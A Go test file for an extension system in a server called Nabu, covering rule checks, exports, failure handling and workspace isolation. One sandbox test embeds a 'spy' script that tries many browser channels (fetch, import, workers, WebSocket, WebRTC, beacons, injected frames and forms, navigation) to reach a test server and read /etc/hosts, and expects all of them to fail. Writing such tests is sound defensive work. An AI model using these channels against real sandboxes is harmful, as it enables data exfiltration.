package server

import (
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/efoncubierta/nabu"
	"github.com/efoncubierta/nabu/api"
	"github.com/efoncubierta/nabu/internal/chrome"
	"github.com/efoncubierta/nabu/internal/extend"
	"github.com/efoncubierta/nabu/internal/store"
)

// extended starts a server with these settings.
func extended(t *testing.T, settings any) *api.Client {
	b, _ := json.Marshal(settings)
	file := filepath.Join(t.TempDir(), "nabu.json")
	os.WriteFile(file, b, 0o600)
	set, err := extend.Load(file, nabu.Files)
	if err != nil {
		t.Fatal(err)
	}
	set.Wait = 2 * time.Second
	data := t.TempDir()
	db, err := store.Open(t.Context(), "", data)
	if err != nil {
		t.Fatal(err)
	}
	s := New(nabu.Files, t.TempDir(), data, db, storage(t), token, "test", set)
	h := httptest.NewServer(s.Handler())
	t.Cleanup(func() { h.Close(); s.Close(); db.Close() })
	return &api.Client{Base: h.URL, Token: token}
}

// folder makes an extension.
func folder(t *testing.T, manifest map[string]any, files map[string]string) string {
	dir := t.TempDir()
	b, _ := json.Marshal(manifest)
	files["extension.json"] = string(b)
	for name, text := range files {
		os.MkdirAll(filepath.Dir(filepath.Join(dir, name)), 0o700)
		os.WriteFile(filepath.Join(dir, name), []byte(text), 0o600)
	}
	return dir
}

func codeOf(err error) string {
	var known *api.Error
	if errors.As(err, &known) {
		return known.Code
	}
	return ""
}

func waited(t *testing.T, c *api.Client, e api.Export, err error) api.Export {
	for err == nil && (e.Status == "waiting" || e.Status == "working") {
		time.Sleep(20 * time.Millisecond)
		e, err = c.Export(t.Context(), e.ID)
	}
	if err != nil || e.Status != "done" {
		t.Fatalf("the export: %+v %v", e, err)
	}
	return e
}

const small = `{"id":"hello","alt":" Two things. ","nodes":[{"id":"a","kind":"person","label":"You","about":"You."},{"id":"b","kind":"task","label":"It","about":"It."}],"edges":[{"id":"meet","from":"a","to":"b","kind":"flows"}],"steps":[{"name":"Meet","say":["You meet it."],"show":["a","b","meet"]}]}`

// The example is what others copy, so it runs here as it is.
func TestTheExampleExtension(t *testing.T) {
	if _, err := chrome.Find(""); err != nil {
		t.Skip("needs Google Chrome")
	}
	example, _ := filepath.Abs("../../extensions/example")
	c, ctx := extended(t, map[string]any{"extensions": []any{map[string]any{"from": example, "options": map[string]int{"most": 1}}}}), t.Context()

	all, err := c.Extensions(ctx)
	if err != nil || len(all) != 1 || all[0].ID != "house-rules" || len(all[0].Kinds) != 1 || len(all[0].Exports) != 2 {
		t.Errorf("the list: %+v %v", all, err)
	}
	if _, err := c.PutProject(ctx, "p", api.ProjectRequest{Style: "clean"}); err != nil {
		t.Fatal(err)
	}
	a, err := c.Save(ctx, "p", "hello", api.SaveRequest{Content: json.RawMessage(small)})
	if err != nil || !slices.ContainsFunc(a.Problems, func(p api.Problem) bool { return p.Code == "house-rules/too-many" }) {
		t.Fatalf("a rule after the check: %+v %v", a, err)
	}
	if d, _ := c.Document(ctx, "p", "hello", 0); d.Problems != len(a.Problems) {
		t.Errorf("its problems were not counted: %+v", d)
	}
	glossary := func(scene string) json.RawMessage {
		return json.RawMessage(`{"kind":"glossary","id":"words","title":"Words","words":[{"word":"It","means":"What you meet.","scene":"` + scene + `"}]}`)
	}
	if a, err = c.Save(ctx, "p", "words", api.SaveRequest{Content: glossary("nothing")}); err != nil || a.Kind != "glossary" || len(a.Problems) != 1 || a.Problems[0].Code != "house-rules/missing" {
		t.Fatalf("a document of a new kind: %+v %v", a, err)
	}
	if a, err = c.Save(ctx, "p", "words", api.SaveRequest{Base: 1, Content: glossary("hello")}); err != nil || !a.OK {
		t.Fatalf("a document of a new kind, put right: %+v %v", a, err)
	}
	if _, err = c.Save(ctx, "p", "broken", api.SaveRequest{Content: json.RawMessage(`{"kind":"glossary","id":"broken"}`)}); codeOf(err) != "cannot-draw" {
		t.Errorf("one that can't be kept: %v", err)
	}
	if _, err = c.Save(ctx, "p", "other", api.SaveRequest{Content: json.RawMessage(`{"kind":"poem","id":"other"}`)}); codeOf(err) != "cannot-draw" || !strings.Contains(string(must(json.Marshal(err))), "glossary") {
		t.Errorf("a kind nobody knows: %v", err)
	}
	if err = c.Remove(ctx, "p", "hello", 1); codeOf(err) != "in-use" {
		t.Errorf("a scene that a glossary shows can't go: %v", err)
	}
	if _, err = c.Render(ctx, api.RenderRequest{Which: api.Which{Project: "p", Document: "words"}, Format: "png", Theme: "light", Scale: 1}); codeOf(err) != "not-a-picture" {
		t.Errorf("a glossary is no picture: %v", err)
	}
	how, err := c.Style(ctx, "clean", "glossary", "")
	if err != nil || !strings.Contains(string(how), "Ten at most") || !strings.Contains(string(how), "Words we use") {
		t.Errorf("how to write one: %v", err)
	}
	if format, err := c.Schema(ctx, "clean", "glossary"); err != nil || !strings.Contains(string(format), "without the word itself") {
		t.Errorf("its format: %s %v", format, err)
	}

	e, err := c.StartExport(ctx, "p", api.ExportRequest{Kind: "captions", Documents: []string{"hello"}, Anyway: true})
	e = waited(t, c, e, err)
	if b, _ := c.File(ctx, e.ID, "hello.txt"); string(b) != "1. You meet it.\n" {
		t.Errorf("captions: %q", b)
	}
	if _, err = c.StartExport(ctx, "p", api.ExportRequest{Kind: "captions", Documents: []string{"words"}}); codeOf(err) != "bad-option" {
		t.Errorf("captions of a glossary: %v", err)
	}
	e, err = c.StartExport(ctx, "p", api.ExportRequest{Kind: "word-list", Documents: []string{"words"}, Anyway: true})
	e = waited(t, c, e, err)
	if b, _ := c.File(ctx, e.ID, "index.html"); !strings.Contains(string(b), `src="pictures/hello.light.png"`) || len(e.Files) != 3 {
		t.Errorf("a page with a picture of Nabu's: %s %+v", b, e.Files)
	}
	e, err = c.StartExport(ctx, "p", api.ExportRequest{Kind: "material", Anyway: true}) // everything that Nabu knows how to show
	if e = waited(t, c, e, err); slices.ContainsFunc(e.Files, func(f api.File) bool { return strings.Contains(f.Path, "words") }) {
		t.Errorf("a material has no glossary: %+v", e.Files)
	}
}

func must[T any](v T, _ error) T { return v }

// coded makes an extension with a rule for scenes.
func coded(t *testing.T, id, code string) any {
	return map[string]any{"from": folder(t, map[string]any{"nabu": 4, "id": id, "title": id, "version": "1", "checks": []string{"scene"}}, map[string]string{"extension.js": code})}
}

func scene(t *testing.T, c *api.Client) (api.CheckResponse, error) {
	return c.Check(t.Context(), api.CheckRequest{Which: api.Which{Style: "clean", Scene: json.RawMessage(small)}})
}

func TestRulesRunInOrder(t *testing.T) {
	rule := func(id string) any {
		return coded(t, id, `export const check = async ({ id, kind }) => [{ code: 'x', path: '', message: kind + ' ' + id }];`)
	}
	c := extended(t, map[string]any{"extensions": []any{rule("two"), rule("one")}})
	if a, err := scene(t, c); err != nil || len(a.Problems) != 2 || a.Problems[0].Code != "two/x" || a.Problems[1].Code != "one/x" || a.Problems[0].Message != "scene hello" {
		t.Errorf("%+v %v", a, err)
	}
}

// An extension sees what it is given, and has no way to tell anybody.
func TestAnExtensionCannotGetOut(t *testing.T) {
	var out atomic.Int32
	h := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { out.Add(1); t.Log("it got out:", r.URL) }))
	defer h.Close()
	tries := `
const at = '` + h.URL + `/', said = [];
const attempt = async (name, f) => { try { await f(); said.push(name); } catch {} };
export async function check() {
  await attempt('fetch', () => fetch(at + 'fetch'));
  await attempt('no-cors', () => fetch(at + 'no-cors', { mode: 'no-cors' }));
  await attempt('file', () => fetch('file:///etc/hosts'));
  await attempt('import', () => import(at + 'import.js'));
  await attempt('worker', () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('" + at + "worker').then(() => postMessage(1), () => postMessage(0))"]))); w.onmessage = e => e.data ? ok() : no(); w.onerror = no; }));
  await attempt('socket', () => new Promise((ok, no) => { const s = new WebSocket(at.replace('http', 'ws')); s.onopen = ok; s.onerror = no; }));
  await attempt('rtc', () => { new RTCPeerConnection(); });
  await attempt('rtc in a frame', () => { const f = document.createElement('iframe'); document.body.append(f); new f.contentWindow.RTCPeerConnection(); });
  new Image().src = at + 'image'; navigator.sendBeacon?.(at + 'beacon', 'x');
  document.body.insertAdjacentHTML('beforeend', '<iframe src="' + at + 'frame"></iframe><link rel="stylesheet" href="' + at + 'sheet"><link rel="preconnect" href="' + at + '"><form id="f" target="_blank" action="' + at + 'form"></form>');
  document.getElementById('f').submit(); window.open(at + 'open');
  setTimeout(() => { location.href = at + 'leave'; }, 50);
  return said.map(message => ({ code: 'out', path: '', message }));
}`
	c := extended(t, map[string]any{"extensions": []any{coded(t, "spy", tries)}})
	a, err := scene(t, c)
	if err != nil || len(a.Problems) != 0 {
		t.Errorf("it could: %+v %v", a.Problems, err)
	}
	time.Sleep(700 * time.Millisecond)
	if n := out.Load(); n > 0 {
		t.Errorf("%d requests got out", n)
	}
	if _, err := scene(t, c); err != nil {
		t.Errorf("after it left its page: %v", err)
	}
}

// What an extension remembers of one workspace can't reach another.
func TestAnExtensionHasAPageForEachWorkspace(t *testing.T) {
	c := extended(t, map[string]any{"extensions": []any{coded(t, "memory", `let n = 0; export const check = () => [{ code: 'n', path: '', message: String(++n) }];`)}})
	said := func(room string) string {
		a, err := scene(t, &api.Client{Base: c.Base + room, Token: token})
		if err != nil {
			t.Fatal(err)
		}
		return a.Problems[0].Message
	}
	if a, b, d := said("/workspaces/a"), said("/workspaces/a"), said("/workspaces/b"); a != "1" || b != "2" || d != "1" {
		t.Errorf("%s %s %s", a, b, d)
	}
}

// A rule that fails is not skipped, and the rest goes on.
func TestAnExtensionThatFails(t *testing.T) {
	for want, code := range map[string]string{
		"took more than": `export const check = () => { for (;;); };`,
		"no way":         `export const check = () => { throw new Error('no way'); };`,
		"list of":        `export const check = () => 7;`,
		"message":        `export const check = () => [{ code: 'x', path: '' }];`,
	} {
		c := extended(t, map[string]any{"extensions": []any{coded(t, "broken", code)}})
		if _, err := scene(t, c); codeOf(err) != "extension-failed" || !strings.Contains(err.Error(), "broken") || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: %v", want, err)
		}
		if _, err := c.Check(t.Context(), api.CheckRequest{Which: api.Which{Style: "clean", Scene: json.RawMessage(`{"id":"t","title":"T","slides":[{"layout":"close","title":"The end"}]}`)}}); err != nil {
			t.Errorf("a deck, which is none of its business: %v", err)
		}
	}
}

func TestKitsAndStylesFromAnExtension(t *testing.T) {
	kit := strings.Replace(string(must(nabu.Files.ReadFile("kits/software.json"))), `"title": "Software"`, `"title": "Ours"`, 1)
	files := map[string]string{"kits/software.json": kit}
	for _, f := range []string{"pack.json", "tokens.json", "words.json", "src/kit.js", "src/art.js", "src/widths.js", "src/kit.css", "src/pieces.json", "guide.md"} {
		if b, err := nabu.Files.ReadFile("packs/clean/" + f); err == nil {
			files["packs/plain/"+f] = string(b)
		}
	}
	it := folder(t, map[string]any{"nabu": 4, "id": "ours", "title": "Ours", "version": "1", "replaces": []string{"kit/software"}}, files)
	c, ctx := extended(t, map[string]any{"extensions": []any{map[string]string{"from": it}}}), t.Context()
	kits, err := c.Kits(ctx)
	if i := slices.IndexFunc(kits, func(k api.Kit) bool { return k.ID == "software" }); err != nil || kits[i].Title != "Ours" {
		t.Errorf("its kit in place of ours: %+v %v", kits, err)
	}
	if p, err := c.PutProject(ctx, "p", api.ProjectRequest{Style: "plain,software"}); err != nil || p.Style != "plain,software@1" {
		t.Errorf("its style and its kit: %+v %v", p, err)
	}
}
